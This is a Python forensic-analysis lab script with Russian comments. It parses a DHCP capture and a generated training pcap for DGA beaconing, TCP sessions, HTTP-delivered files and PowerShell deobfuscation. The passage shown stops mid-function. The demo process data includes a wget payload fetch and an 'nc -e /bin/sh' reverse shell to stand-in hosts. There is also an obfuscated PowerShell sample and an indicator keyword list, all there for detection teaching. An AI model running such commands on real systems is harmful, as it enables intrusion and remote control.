#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ДЗ (лабораторная работа): анализ сетевого дампа — форензика.
Автор: Гаврюсев Сергей Юрьевич

Запускается сверху вниз: разбирает ПРЕДОСТАВЛЕННЫЙ дамп data/dhcp_provided.pcapng
(DHCP/DORA-обмен: события, транзакции, IP/MAC), затем учебный pcap (DNS-запросы,
TCP-сессии, файлы в HTTP), строит графики и логи и сохраняет результаты в
csv/json/png.

Предоставленный дамп — реальный (реальный DHCP-обмен, 2004 г., DNS-запросов в нём
нет — это зафиксировано в выводах). Учебный дамп — генерируется скриптом
(TEST-NET 203.0.113/198.51.100/192.0.2, домены *.test) и нужен для артефактов,
которых в DHCP-дампе нет: DNS/beaconing/DGA и файлов в открытом HTTP.
Процессы/соединения — демо-набор учебного курса (аналог вывода Volatility
pslist/netscan; дампа памяти в задании нет, путь здесь — pyshark/TShark).
"""
import asyncio
import base64
import concurrent.futures
import hashlib
import json
import math
import os
import random
import re
import shutil
import socket
import struct
import subprocess
import sys
from collections import Counter

import matplotlib

matplotlib.use("Agg")  # для неинтерактивного прогона; в Jupyter можно убрать
import matplotlib.pyplot as plt
import pandas as pd
import seaborn as sns

sns.set_theme(style="whitegrid")

BASE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(BASE, "data")
OUT = os.path.join(BASE, "outputs")
EXTRACTED = os.path.join(BASE, "extracted")
for d in (DATA, OUT, EXTRACTED):
    os.makedirs(d, exist_ok=True)

HAVE_TSHARK = shutil.which("tshark") is not None
try:
    import pyshark

    HAVE_PYSHARK = True
except ImportError:
    HAVE_PYSHARK = False


def in_thread(fn, *args, **kwargs):
    """PyShark работает на asyncio; в Jupyter цикл событий уже занят,
    поэтому гоняем его в отдельном потоке с новым loop (nest_asyncio не нужен)."""

    def work():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            return fn(*args, **kwargs)
        finally:
            loop.close()

    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as ex:
        return ex.submit(work).result()


print("TShark:", HAVE_TSHARK, "| PyShark:", HAVE_PYSHARK)


# ============================================================
# Этап 1. Загрузка данных: предоставленный дамп (data/dhcp_provided.pcapng)
# ============================================================
PROVIDED = os.path.join(DATA, "dhcp_provided.pcapng")
DHCP_TYPES = {1: "Discover", 2: "Offer", 3: "Request", 4: "Decline",
              5: "ACK", 6: "NAK", 7: "Release", 8: "Inform"}


def read_pcapng(path):
    """Мини-парсер pcapng (запасной путь, если PyShark/TShark недоступен).
    Читает Enhanced Packet Block; little-endian, масштаб времени — мкс."""
    data = open(path, "rb").read()
    off = 0
    res = []
    while off + 12 <= len(data):
        btype, blen = struct.unpack("<II", data[off:off + 8])
        if data[off:off + 4] == b"\x0a\x0d\x0d\x0a":  # SHB: проверка порядка байт
            if data[off + 8:off + 12] != b"\x4d\x3c\x2b\x1a":
                raise RuntimeError("pcapng с big-endian byte-order не поддерживается")
        elif btype == 6:  # Enhanced Packet Block
            _, ts_hi, ts_lo, cap_len, _ = struct.unpack("<IIIII", data[off + 8:off + 28])
            res.append((ts_hi << 32 | ts_lo, data[off + 28:off + 28 + cap_len]))
        off += blen
    return res


def parse_dhcp_payload(payload):
    """Разбор BOOTP/DHCP из payload UDP по RFC 2131 (минимум для артефактов)."""
    xid = payload[4:8].hex()
    chaddr = ":".join(f"{b:02x}" for b in payload[28:34])
    opts = {}
    i = payload.find(b"\x63\x82\x53\x63")  # magic cookie DHCP
    if i >= 0:
        i += 4
        while i < len(payload):
            code = payload[i]
            if code == 255:
                break
            if code == 0:
                i += 1
                continue
            ln = payload[i + 1]
            opts[code] = payload[i + 2:i + 2 + ln]
            i += 2 + ln

    def ipv4(code):
        v = opts.get(code)
        return socket.inet_ntoa(v) if v and len(v) == 4 else ""

    return {"message": DHCP_TYPES.get(opts.get(53, b"\x00")[0], str(opts.get(53, b"\x00")[0])), "xid": "0x" + xid,
            "client_mac": chaddr, "yiaddr": socket.inet_ntoa(payload[16:20]),
            "server_id": ipv4(54), "lease_s": int.from_bytes(opts.get(51, b"\x00"), "big") if 51 in opts else "",
            "requested_ip": ipv4(50), "mask": ipv4(1),
            "renewal_s": int.from_bytes(opts[58], "big") if 58 in opts else "",
            "rebind_s": int.from_bytes(opts[59], "big") if 59 in opts else ""}


def dhcp_from_provided_pyshark(path):
    """Основной путь — PyShark (обёртка TShark), в отдельном потоке с новым loop."""
    rows = []
    cap = pyshark.FileCapture(path, keep_packets=False)

    def g(layer, attr):
        try:
            return getattr(layer, attr)
        except AttributeError:
            return ""

    for p in cap:  # без break: иначе процесс TShark не закроется корректно
        if "DHCP" not in p:
            continue
        d = p.dhcp
        rows.append({"frame": int(p.frame_info.number), "time": p.sniff_time,
                     "src_ip": p.ip.src, "dst_ip": p.ip.dst,
                     "sport": int(p.udp.srcport), "dport": int(p.udp.dstport),
                     "message": DHCP_TYPES.get(int(d.option_dhcp), str(d.option_dhcp)),
                     "xid": d.id, "client_mac": d.hw_mac_addr, "yiaddr": g(d, "ip_your"),
                     "server_id": g(d, "option_dhcp_server_id"),
                     "lease_s": g(d, "option_ip_address_lease_time"),
                     "requested_ip": g(d, "option_requested_ip_address"), "mask": g(d, "option_subnet_mask"),
                     "renewal_s": g(d, "option_renewal_time_value"),
                     "rebind_s": g(d, "option_rebinding_time_value")})
    cap.close()
    return pd.DataFrame(rows)


def dhcp_from_provided_pure(path):
    """Запасной путь без TShark: свой разбор pcapng/eth/ip/udp/dhcp (struct)."""
    from datetime import datetime, timezone
    rows = []
    for ts_us, pkt in read_pcapng(path):
        if pkt[12:14] != b"\x08\x00":
            continue
        ip = pkt[14:]
        ihl = (ip[0] & 15) * 4
        if ip[9] != 17:  # только UDP
            continue
        l4 = ip[ihl:]
        sp, dp = struct.unpack("!HH", l4[:4])
        if 67 not in (sp, dp):
            continue
        row = {"frame": len(rows) + 1,
               "time": datetime.fromtimestamp(ts_us / 1e6, tz=timezone.utc).astimezone().replace(tzinfo=None),
               "src_ip": socket.inet_ntoa(ip[12:16]), "dst_ip": socket.inet_ntoa(ip[16:20]),
               "sport": sp, "dport": dp}
        row.update(parse_dhcp_payload(l4[8:]))
        rows.append(row)
    return pd.DataFrame(rows)


used_pyshark_provided = False
if HAVE_PYSHARK and HAVE_TSHARK:
    try:
        # в Jupyter этот вызов нужно гонять через in_thread (цикл событий уже занят);
        # при запуске скриптом прямой вызов работает надёжнее
        df_provided = in_thread(dhcp_from_provided_pyshark, PROVIDED) if "ipykernel" in sys.modules \
            else dhcp_from_provided_pyshark(PROVIDED)
        used_pyshark_provided = df_provided is not None and len(df_provided) > 0
    except Exception as e:
        print("PyShark не сработал на pcapng, переходим на чистый Python:", repr(e)[:200])
if not used_pyshark_provided:
    df_provided = dhcp_from_provided_pure(PROVIDED)
print("Предоставленный дамп — источник:", "PyShark" if used_pyshark_provided else "чистый Python (мини-парсер pcapng)",
      "| пакетов:", len(df_provided))
print(df_provided.to_string(index=False))
df_provided.to_csv(os.path.join(OUT, "dhcp_events.csv"), index=False)

# транзакции DORA по xid (client -> server)
tr = df_provided.groupby("xid").agg(
    messages=("message", lambda s: " -> ".join(s)), client_mac=("client_mac", "first"),
    offered_ip=("yiaddr", lambda s: next((x for x in s if x and x != "0.0.0.0"), "")),
    server_id=("server_id", lambda s: next((x for x in s if x), "")),
    lease_s=("lease_s", lambda s: next((x for x in s if x != ""), "")),
    t_first=("time", "min"), t_last=("time", "max")).reset_index()
tr["response_ms"] = (pd.to_datetime(tr["t_last"]) - pd.to_datetime(tr["t_first"])).dt.total_seconds() * 1000
print(tr.to_string(index=False))
tr.to_csv(os.path.join(OUT, "dhcp_transactions.csv"), index=False)

# визуализация предоставленного дампа: таймлайн событий DORA
df_provided["time"] = pd.to_datetime(df_provided["time"])
order = ["Discover", "Offer", "Request", "ACK"]
fig, ax = plt.subplots(figsize=(10, 3.2))
for i, m in enumerate(order):
    t = df_provided[df_provided["message"] == m]["time"]
    if len(t):
        ax.scatter(t, [i] * len(t), s=90, marker="o" if m in ("Discover", "Request") else "s",
                   label=m, zorder=3)
for _, r in df_provided.iterrows():
    ax.annotate(f'#{r["frame"]} {r["message"]}\n{r["src_ip"]} -> {r["dst_ip"]}',
                (r["time"], order.index(r["message"])), textcoords="offset points",
                xytext=(0, 12), ha="center", fontsize=7)
ax.set_yticks(range(len(order)), order)
ax.set_ylim(-0.5, len(order) - 0.2)
ax.set_title("Предоставленный дамп: события DHCP (DORA)")
ax.set_xlabel("Время")
ax.legend(loc="lower right")
fig.autofmt_xdate()
fig.tight_layout()
fig.savefig(os.path.join(OUT, "dhcp_timeline.png"), dpi=150)
plt.show()

provided_ips = sorted(set(df_provided["src_ip"]) | set(df_provided["dst_ip"]))
provided_macs = sorted(set(df_provided["client_mac"]))
provided = {
    "file": os.path.join("data", "dhcp_provided.pcapng"),
    "packets": int(len(df_provided)),
    "pyshark_used": bool(used_pyshark_provided),
    "events": df_provided.to_dict(orient="records"),
    "transactions": tr.to_dict(orient="records"),
    "unique_ips": provided_ips, "unique_macs": provided_macs,
}
def _csum(b):
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def eth_ip(proto, src, dst, payload):
    ip = struct.pack(
        "!BBHHHBBH4s4s",
        0x45, 0, 20 + len(payload), random.randint(1, 65535), 0, 64, proto, 0,
        socket.inet_aton(src), socket.inet_aton(dst),
    )
    ip = ip[:10] + struct.pack("!H", _csum(ip)) + ip[12:]
    return b"\x00\x11\x22\x33\x44\x55" + b"\x66\x77\x88\x99\xaa\xbb" + b"\x08\x00" + ip + payload


def tcp(src, dst, sp, dp, seq, ack, flags, data=b""):
    h = struct.pack("!HHIIBBHHH", sp, dp, seq, ack, 5 << 4, flags, 64240, 0, 0)
    return eth_ip(6, src, dst, h + data)


def udp(src, dst, sp, dp, data):
    return eth_ip(17, src, dst, struct.pack("!HHHH", sp, dp, 8 + len(data), 0) + data)


def dns_query(name, qid=None):
    qid = qid or random.randint(1, 65535)
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0"
    return struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0) + q + struct.pack("!HH", 1, 1)


def http_flow(t, client, server, cport, path, body, host="files.example.test"):
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\n\r\n").encode()
    resp = (
        f"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
        f"Content-Length: {len(body)}\r\n\r\n"
    ).encode() + body
    out = []
    s, r = 1000, 5000
    out += [
        (t, tcp(client, server, cport, 80, s, 0, 0x02)),
        (t + .001, tcp(server, client, 80, cport, r, s + 1, 0x12)),
        (t + .002, tcp(client, server, cport, 80, s + 1, r + 1, 0x10)),
        (t + .003, tcp(client, server, cport, 80, s + 1, r + 1, 0x18, req)),
        (t + .010, tcp(server, client, 80, cport, r + 1, s + 1 + len(req), 0x18, resp)),
        (t + .011, tcp(client, server, cport, 80, s + 1 + len(req), r + 1 + len(resp), 0x11)),
    ]
    return out


def write_pcap(path, packets):
    with open(path, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for ts, pkt in sorted(packets, key=lambda x: x[0]):
            f.write(struct.pack("<IIII", int(ts), int((ts % 1) * 1e6), len(pkt), len(pkt)) + pkt)


# Обфусцированный PowerShell, «скачанный» по HTTP (учебный, безопасный)
OBF_PS1 = r"""sV ("{0}{1}" -f'Q','zA7') ([typE]("{2}{0}{1}"-f 'ST','eM.Net.Dns','Sy'))
${a} = ("{0}{1}{2}" -f 'tra','ining','-demo')
${B} = ("{1}{0}" -f '.77','198.51.100')
${C} = 8080
${d} = ("{0}{1}" -f 'upda','te.dll')
${f} = (('k9'+'1&Tz{0}W%'+'4'+'2u'+'x') -F[cHar]36)
${g} = ((("{2}{0}{3}{1}"-f 'Windowsf3h','svchost.exe','C:f3h','System32f3h'))."r`EPlAcE"('f3h',[StRINg][ChaR]92))
${h} = ("{1}{0}" -f'xplorer','e')
${u} = "http://${B}:${C}/${d}"
${m} = ("{1}{0}{2}"-f'art-Pro','St','cess')
Wr`ITe-`HoSt ("{0}{1}" -f 'TRAINING SAMPLE: ','this script only assigns strings')
"""

random.seed(11)
T0 = 1700000000.0
CL, DNS_SRV, WEB = "10.0.0.15", "10.0.0.2", "203.0.113.50"
pk = []
# обычные DNS-запросы (фон)
for i, n in enumerate(["www.example.test"] * 25 + ["mail.example.test"] * 10):
    pk.append((T0 + i * 20, udp(CL, DNS_SRV, 40000 + i, 53, dns_query(n))))
# всплеск DGA-подобных запросов к «странному» домену (beaconing)
for i in range(40):
    sub = "".join(random.choice("abcdefghijklmnop0123456789") for _ in range(22))
    pk.append((T0 + 500 + i * 3, udp(CL, DNS_SRV, 41000 + i, 53, dns_query(sub + ".cdn-sync.test"))))
# HTTP: страница, скрипт, библиотека
pk += http_flow(T0 + 700, CL, WEB, 50101, "/index.html", b"<html>welcome</html>", host="files.example.test")
pk += http_flow(T0 + 710, CL, WEB, 50102, "/stage2.ps1", OBF_PS1.encode(), host="files.example.test")
pk += http_flow(T0 + 720, CL, WEB, 50103, "/module.dll", b"MZ" + b"TRAINING-DLL-PLACEHOLDER" * 8, host="files.example.test")

PCAP = os.path.join(DATA, "training2.pcap")
write_pcap(PCAP, pk)
print("Пакетов в дампе:", len(pk), "| размер файла:", os.path.getsize(PCAP), "байт")


# Демо-набор процессов/соединений (аналог вывода Volatility pslist/netscan)
procs = pd.DataFrame([
    (1, 0, "init", 0, "2024-03-01 08:00:01", "/sbin/init"),
    (2, 0, "kthreadd", 0, "2024-03-01 08:00:01", "[kthreadd]"),
    (412, 1, "sshd", 0, "2024-03-01 08:00:20", "/usr/sbin/sshd -D"),
    (530, 1, "apache2", 0, "2024-03-01 08:00:25", "/usr/sbin/apache2 -k start"),
    (544, 1, "mysqld", 104, "2024-03-01 08:00:27", "/usr/sbin/mysqld"),
    (1204, 412, "sshd", 0, "2024-03-01 09:15:40", "sshd: admin [priv]"),
    (1210, 1204, "bash", 1000, "2024-03-01 09:15:44", "-bash"),
    (1788, 530, "apache2", 33, "2024-03-01 11:42:09", "/usr/sbin/apache2 -k start"),
    (2301, 1788, "sh", 33, "2024-03-01 11:42:31",
     "sh -c id; uname -a; wget http://203.0.113.50/k -O /tmp/.x/kworker"),
    (2305, 2301, "nc", 33, "2024-03-01 11:43:02", "nc -e /bin/sh 203.0.113.50 4444"),
    (2310, 2301, "kworker", 33, "2024-03-01 11:43:20", "/tmp/.x/kworker -c 198.51.100.23:8080"),
    (2400, 1210, "vim", 1000, "2024-03-01 11:50:00", "vim notes.txt"),
], columns=["PID", "PPID", "COMM", "UID", "START", "ARGS"])
procs["START"] = pd.to_datetime(procs["START"])

socks = pd.DataFrame([
    (530, "apache2", "TCP", "0.0.0.0", 80, "0.0.0.0", 0, "LISTEN"),
    (530, "apache2", "TCP", "0.0.0.0", 443, "0.0.0.0", 0, "LISTEN"),
    (412, "sshd", "TCP", "0.0.0.0", 22, "0.0.0.0", 0, "LISTEN"),
    (544, "mysqld", "TCP", "0.0.0.0", 3306, "0.0.0.0", 0, "LISTEN"),
    (1204, "sshd", "TCP", "10.0.0.5", 22, "192.0.2.10", 51544, "ESTABLISHED"),
    (1788, "apache2", "TCP", "10.0.0.5", 80, "192.0.2.77", 40122, "ESTABLISHED"),
    (2305, "nc", "TCP", "10.0.0.5", 52311, "203.0.113.50", 4444, "ESTABLISHED"),
    (2310, "kworker", "TCP", "10.0.0.5", 52390, "198.51.100.23", 8080, "ESTABLISHED"),
], columns=["PID", "COMM", "PROTO", "LADDR", "LPORT", "RADDR", "RPORT", "STATE"])


# ============================================================
# Processes: эвристики подозрительного
# ============================================================
parent = procs[["PID", "COMM"]].rename(columns={"COMM": "PCOMM"})
p = procs.merge(parent, left_on="PPID", right_on="PID", how="left", suffixes=("", "_parent"))

shell_net = p["COMM"].isin(["sh", "bash", "nc"]) & p["PCOMM"].isin(["apache2", "nginx"])
reason_shell = "shell/net utility spawned by web server"

from_weird = p["ARGS"].str.contains(
    r"(?:^|\s|/)(?:/tmp/|/dev/shm/|/\.[^/]+/)", regex=True) | p["ARGS"].str.startswith(
    ("/tmp/", "/dev/shm/", "/."))
reason_weird = "started from /tmp, /dev/shm or hidden dir"

suspicious_procs = p[shell_net | from_weird].copy()
REASON_SHELL = "shell/net utility spawned by web server"
REASON_WEIRD = "started from /tmp, /dev/shm or hidden dir"
suspicious_procs["REASON"] = ["; ".join([r for r, m in ((REASON_SHELL, shell_net[i]), (REASON_WEIRD, from_weird[i])) if m])
                              for i in suspicious_procs.index]
suspicious_procs = suspicious_procs[["PID", "PPID", "PCOMM", "COMM", "START", "ARGS", "REASON"]]
print(suspicious_procs.to_string(index=False))
suspicious_procs.to_csv(os.path.join(OUT, "processes_suspicious.csv"), index=False)
procs.to_csv(os.path.join(OUT, "processes.csv"), index=False)


# ============================================================
# Connections: ESTABLISHED + внешний адрес + нестандартный порт
# ============================================================
def is_external(ip):
    return not (ip.startswith("10.") or ip == "0.0.0.0")


susp_socks = socks[
    (socks.STATE == "ESTABLISHED")
    & socks.RADDR.apply(is_external)
    & ~socks.RPORT.isin([22, 80, 443])
].copy()
susp_socks = susp_socks.merge(procs[["PID", "ARGS"]], on="PID", how="left")
print(susp_socks.to_string(index=False))
susp_socks.to_csv(os.path.join(OUT, "connections_suspicious.csv"), index=False)
socks.to_csv(os.path.join(OUT, "connections.csv"), index=False)


# ============================================================
# Этап 2. PyShark: DNS-запросы и нормализация в DataFrame
# ============================================================
def pcap_to_df_pyshark(path):
    rows = []
    cap = pyshark.FileCapture(path, keep_packets=False)
    for p in cap:  # без break: иначе процесс TShark не закроется корректно
        if "IP" not in p:
            continue
        row = {"time": p.sniff_time, "src_ip": p.ip.src, "dst_ip": p.ip.dst,
               "proto": p.transport_layer, "length": int(p.length)}
        if "TCP" in p:
            row.update(sport=int(p.tcp.srcport), dport=int(p.tcp.dstport), stream=int(p.tcp.stream))
        elif "UDP" in p:
            row.update(sport=int(p.udp.srcport), dport=int(p.udp.dstport))
        if "DNS" in p and hasattr(p.dns, "qry_name"):
            row["dns_query"] = p.dns.qry_name
        rows.append(row)
    cap.close()
    return pd.DataFrame(rows)


def read_pcap(path):
    data = open(path, "rb").read()
    off = 24
    res = []
    while off + 16 <= len(data):
        sec, usec, cl, ol = struct.unpack("<IIII", data[off:off + 16])
        off += 16
        res.append((sec + usec / 1e6, data[off:off + cl]))
        off += cl
    return res


def parse_packet(pkt):
    if pkt[12:14] != b"\x08\x00":
        return None
    ip = pkt[14:]
    ihl = (ip[0] & 15) * 4
    proto = ip[9]
    d = {"src_ip": socket.inet_ntoa(ip[12:16]), "dst_ip": socket.inet_ntoa(ip[16:20]),
         "proto": {6: "TCP", 17: "UDP"}.get(proto, str(proto)), "length": len(pkt)}
    l4 = ip[ihl:]
    if proto == 6:
        sp, dp, _, _, off2, fl = struct.unpack("!HHIIBB", l4[:14])
        d.update(sport=sp, dport=dp, tcp_flags=fl, payload=l4[(off2 >> 4) * 4:])
    elif proto == 17:
        sp, dp, _, _ = struct.unpack("!HHHH", l4[:8])
        d.update(sport=sp, dport=dp, tcp_flags=0, payload=l4[8:])
    return d


def parse_dns_name(p):
    i = 12
    parts = []
    while p[i]:
        n = p[i]
        parts.append(p[i + 1:i + 1 + n].decode())
        i += 1 + n
    return ".".join(parts)


def pcap_to_df_pure(path):
    rows = []
    for ts, pkt in read_pcap(path):
        d = parse_packet(pkt)
        if d:
            d["time"] = pd.to_datetime(ts, unit="s")
            if d["proto"] == "UDP" and d["dport"] == 53:
                d["dns_query"] = parse_dns_name(d["payload"])
            d.pop("payload", None)
            rows.append(d)
    return pd.DataFrame(rows)


used_pyshark = False
if HAVE_PYSHARK and HAVE_TSHARK:
    try:
        df = in_thread(pcap_to_df_pyshark, PCAP) if "ipykernel" in sys.modules else pcap_to_df_pyshark(PCAP)
        used_pyshark = df is not None and len(df) > 0
    except Exception as e:
        print("PyShark не сработал, переходим на чистый Python:", repr(e)[:200])
if not used_pyshark:
    df = pcap_to_df_pure(PCAP)
print("Источник:", "PyShark" if used_pyshark else "чистый Python", "| строк:", len(df))


# ============================================================
# TCP-сессии: топ-5 по объёму
# ============================================================
tcp_df = df[df["proto"] == "TCP"].copy()
sess = tcp_df.groupby(["src_ip", "dst_ip"]).agg(packets=("length", "size"), bytes=("length", "sum"))
sess = sess.reset_index().sort_values("bytes", ascending=False)
top5 = sess.head(5)
print(top5.to_string(index=False))

fig, ax = plt.subplots(figsize=(9, 3.5))
t5 = top5.iloc[::-1]
ax.barh(t5["src_ip"] + " -> " + t5["dst_ip"], t5["bytes"] / 1024, color=sns.color_palette("viridis"))
ax.set_xlabel("Объём, КиБ")
ax.set_ylabel("Сессия")
ax.set_title("Топ-5 TCP-сессий по объёму")
fig.tight_layout()
fig.savefig(os.path.join(OUT, "tcp_top5.png"), dpi=150)
plt.show()


# ============================================================
# DNS: частотный анализ + эвристики DGA
# ============================================================
def entropy(s):
    if not s:
        return 0.0
    c = Counter(s)
    n = len(s)
    return -sum(v / n * math.log2(v / n) for v in c.values())


dns = df[df["dns_query"].notna()].copy()
dns["time"] = pd.to_datetime(dns["time"])
dns["domain"] = dns["dns_query"].str.split(".").str[-2:].str.join(".")
dns["sub"] = dns["dns_query"].str.split(".").str[:-2].str.join(".")
dns["len"] = dns["dns_query"].str.len()
dns["entropy"] = dns["sub"].apply(entropy)

summary = dns.groupby("domain").agg(
    queries=("qname" if "qname" in dns else "dns_query", "size"),
    uniq_sub=("sub", "nunique"), avg_len=("len", "mean"), avg_entropy=("entropy", "mean"),
).round(2).sort_values("uniq_sub", ascending=False)
# эвристика: >20 уникальных поддоменов у одного домена — признак DGA/C2
summary["suspicious"] = summary["uniq_sub"] > 20
print(summary.to_string())
summary.reset_index().to_csv(os.path.join(OUT, "domains.csv"), index=False)


# ============================================================
# Визуализация: DNS по времени (минутные окна)
# ============================================================
dns["minute"] = dns["time"].dt.floor("1min")
per_min = dns.pivot_table(index="minute", columns="domain", values="dns_query", aggfunc="count").fillna(0)

fig, ax = plt.subplots(figsize=(11, 4.5))
for col in per_min.columns:
    ax.plot(per_min.index, per_min[col], marker="o", label=col)
ax.set_title("DNS-запросы по времени")
ax.set_xlabel("Время")
ax.set_ylabel("Количество DNS-запросов")
ax.legend()
fig.autofmt_xdate()
fig.tight_layout()
fig.savefig(os.path.join(OUT, "dns_timeline.png"), dpi=150)
plt.show()

# периодичность всплеска (beaconing): интервалы между запросами к подозрительному домену
susp_domain = summary[summary.suspicious].index.tolist()
for dom in susp_domain:
    t = dns[dns.domain == dom]["time"].sort_values()
    gaps = t.diff().dt.total_seconds().dropna()
    print(f"beaconing {dom}: интервалы медиана={gaps.median():.0f}с, разброс={gaps.min():.0f}-{gaps.max():.0f}с")


# ============================================================
# Соединения по процессам (раскраска по состоянию)
# ============================================================
fig, ax = plt.subplots(figsize=(9, 4))
sns.countplot(data=socks, x="COMM", hue="STATE", palette="Set2", ax=ax)
ax.set_xlabel("Процесс")
ax.set_ylabel("Количество соединений")
ax.set_title("Сетевые соединения по процессам")
fig.tight_layout()
fig.savefig(os.path.join(OUT, "connections_by_proc.png"), dpi=150)
plt.show()


# ============================================================
# Файлы в открытом HTTP: расширения + сигнатура тела
# ============================================================
FILE_EXTENSIONS = [".dll", ".ps1", ".cs", ".exe", ".vbs", ".bat", ".js", ".zip"]


def decode_tshark_bytes(s):
    s = s.strip().replace(":", "").replace(",", "")
    if s and len(s) % 2 == 0 and re.fullmatch(r"[0-9a-fA-F]+", s):
        return bytes.fromhex(s)
    return s.encode(errors="replace")


def extract_stream_body(pcap, stream):
    out = subprocess.check_output(
        ["tshark", "-r", pcap, "-Y", f"tcp.stream=={stream} && http.response",
         "-T", "fields", "-e", "http.file_data"])
    return decode_tshark_bytes(out.decode(errors="replace"))


import subprocess  # noqa: E402  (нужен для пути через TShark)


def http_objects_pure(pcap_path):
    reqs, resps = {}, {}
    for ts, pkt in read_pcap(pcap_path):
        d = parse_packet(pkt)
        if not d or d["proto"] != "TCP" or not d["payload"]:
            continue
        pl = d["payload"]
        if pl.startswith((b"GET ", b"POST ")):
            uri = pl.split(b"\r\n", 1)[0].decode(errors="replace").split(" ")[1]
            host = re.search(rb"Host: ([^\r\n]+)", pl)
            reqs[(d["src_ip"], d["sport"], d["dst_ip"])] = {
                "time": pd.to_datetime(ts, unit="s"), "src": d["src_ip"], "dst": d["dst_ip"],
                "host": host.group(1).decode() if host else "", "uri": uri}
        elif pl.startswith(b"HTTP/1."):
            resps[(d["dst_ip"], d["dport"], d["src_ip"])] = pl.partition(b"\r\n\r\n")[2]
    result = []
    for key, r in reqs.items():
        r = dict(r)
        r["body"] = resps.get(key, b"")
        result.append(r)
    return result


def guess_method(pcap_path):
    if not (HAVE_PYSHARK and HAVE_TSHARK):
        return None
    try:
        cap = pyshark.FileCapture(pcap_path, display_filter="http.request", keep_packets=False)
        found = []
        for p in cap:
            try:
                found.append({"time": p.sniff_time, "uri": p.http.request_uri,
                              "stream": int(p.tcp.stream)})
            except AttributeError:
                continue
        cap.close()
        rows = []
        for r in found:
            if r["uri"].lower().split("?")[0].endswith(tuple(FILE_EXTENSIONS)):
                body = extract_stream_body(pcap_path, r["stream"])
                rows.append((r, body))
        return rows
    except Exception as e:
        print("Путь PyShark/TShark для файлов не сработал:", repr(e)[:150])
        return None


rows = guess_method(PCAP)
method = "PyShark/TShark"
if not rows:
    method = "чистый Python (мини-парсер)"
    rows = [(o, o["body"]) for o in http_objects_pure(PCAP)
            if o["uri"].lower().split("?")[0].endswith(tuple(FILE_EXTENSIONS))]

files_report = []
print("Метод:", method)
for r, body in rows:
    name = os.path.basename(r["uri"].split("?")[0])
    is_pe = body[:2] == b"MZ"
    open(os.path.join(EXTRACTED, name), "wb").write(body)
    files_report.append({
        "uri": r["uri"], "size": len(body),
        "sha256": hashlib.sha256(body).hexdigest(), "is_pe": bool(is_pe),
        "file": os.path.join("extracted", name),
    })
    print(f"{name}: uri={r['uri']} size={len(body)} sha256={files_report[-1]['sha256'][:16]}... is_pe={is_pe}")
# проверка по сигнатуре надёжнее расширения: расширение могут подменить,
# а MZ-заголовок означает, что тело — исполняемый PE-файл
pd.DataFrame(files_report).to_csv(os.path.join(OUT, "files.csv"), index=False)


# ============================================================
# Деобфускация PowerShell (только текстовые преобразования)
# ============================================================
LIT = r"""(?:'(?:[^']|'')*'|"[^"$`]*")"""
ARG = r"""(?:'(?:[^']|'')*'|"[^"$`]*"|\[[Cc][Hh][Aa][Rr]\]\s*\d+)"""
FMT_RE = re.compile(r"\(\s*(" + LIT + r")\s*-[fF]\s*(" + ARG + r"(?:\s*,\s*" + ARG + r")*)\s*\)")
ARG_RE = re.compile(ARG)
DQ_RE = re.compile(r'"([^"$`\']*)"')
CONCAT_RE = re.compile(r"'((?:[^']|'')*)'\s*\+\s*'((?:[^']|'')*)'")
PAREN_RE = re.compile(r"\(\s*('(?:[^']|'')*')\s*\)")
BACKTICK_RE = re.compile(r"`(?![0abfnrtv'\"])")
REPLACE_RE = re.compile(
    r"""'((?:[^']|'')*)'\s*\.\s*["']?[Rr][Ee][Pp][Ll][Aa][Cc][Ee]["']?\(\s*'((?:[^']|'')*)'\s*,\s*\[[Ss]tring\]\[[Cc]har\]\s*(\d+)\s*\)""",
    re.I)


def _unquote(tok):
    if tok.startswith("["):
        return chr(int(re.search(r"\d+", tok).group()))
    return tok[1:-1].replace("''", "'")


def _quote(s):
    return "'" + s.replace("'", "''") + "'"


def _format_sub(m):
    template = _unquote(m.group(1))
    args = [_unquote(a) for a in ARG_RE.findall(m.group(2))]
    try:
        res = re.sub(r"\{(\d+)\}", lambda k: args[int(k.group(1))], template)
    except IndexError:
        return m.group(0)
    return _quote(res)


def deobfuscate_ps(text, max_rounds=20, strip_parens=True):
    for _ in range(max_rounds):
        before = text
        text = BACKTICK_RE.sub("", text)
        text = DQ_RE.sub(lambda m: _quote(m.group(1)), text)
        text = CONCAT_RE.sub(lambda m: _quote(m.group(1).replace("''", "'") + m.group(2).replace("''", "'")), text)
        text = FMT_RE.sub(_format_sub, text)
        text = REPLACE_RE.sub(lambda m: _quote(m.group(1).replace(m.group(2), chr(int(m.group(3))))), text)
        if strip_parens:
            text = PAREN_RE.sub(lambda m: m.group(1), text)
        if text == before:
            break
    return text


def resolve_variables(text):
    values = {}
    for m in re.finditer(r"\$\{(\w+)\}\s*=\s*\(?\s*(?:'((?:[^']|'')*)'|(\d+))\s*\)?\s*$", text, re.M):
        values[m.group(1).lower()] = (m.group(2) if m.group(2) is not None else m.group(3)).replace("''", "'")

    def sub_string(m):
        return re.sub(r"\$\{(\w+)\}", lambda k: values.get(k.group(1).lower(), k.group(0)), m.group(0))

    return re.sub(r'"[^"\n]*"', sub_string, text)


ps_clean = resolve_variables(deobfuscate_ps(OBF_PS1))
print(ps_clean)

IOC_PATTERNS = {
    "ipv4": r"\b(?:\d{1,3}\.){3}\d{1,3}\b",
    "url": r"https?://[^\s'\"]+",
    "winpath": r"[A-Za-z]:\\(?:[^\\/:*?\"<>|\r\n']+\\)*[^\\/:*?\"<>|\r\n']+",
    "binary": r"\b[\w\-]+\.(?:dll|exe|ps1|bat|vbs)\b",
}
SUSP_KEYWORDS = ["start-process", "get-process", "reflection", "assembly", "load", "iwr",
                 "invoke-webrequest", "downloadstring", "frombase64string", "-encodedcommand", "hidden"]


def extract_iocs(text):
